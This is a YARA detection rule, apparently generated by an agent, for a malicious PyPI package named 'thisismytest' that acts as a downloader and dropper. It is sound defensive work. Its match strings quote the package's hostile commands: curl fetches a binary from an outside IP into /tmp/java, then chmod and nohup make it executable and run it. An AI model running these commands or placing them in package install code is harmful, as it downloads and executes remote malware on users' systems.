rule CMP198_PyPI_lab_artifacts_revshell
{
    meta:
        description = "Sinh tu dong tu bao cao agent CMP198 (IOC va ma co bang chung)"
        author = "agent"
        date = "2026-12-31"
        hash = "497ce68c4e4c6ffe2d9680af443e8d4edc2ee355e8cfa418a621267bc1a6fff7"
        package = "thisismytest==5.0.0"
        behavior = "downloader_dropper"
    strings:
        $ioc0 = "115.190.98.52" ascii wide nocase
        $ioc0_b64 = "115.190.98.52" base64
        $ioc1 = "/tmp/java" ascii wide nocase
        $near0 = "os.system('curl 115.190.98.52/java -o /tmp/java')" ascii
        $near1 = "if sys.platform != 'darwin':" ascii
        $near2 = "os.system('chmod +x /tmp/java')" ascii
        $near3 = "os.system('nohup /tmp/java &')" ascii
        $near4 = "python_requires='>=3.0'," ascii
        $near5 = "\"Operating System :: OS Independent\"," ascii
    condition:
        filesize < 2MB and (any of ($ioc*) or 5 of ($near*))
}
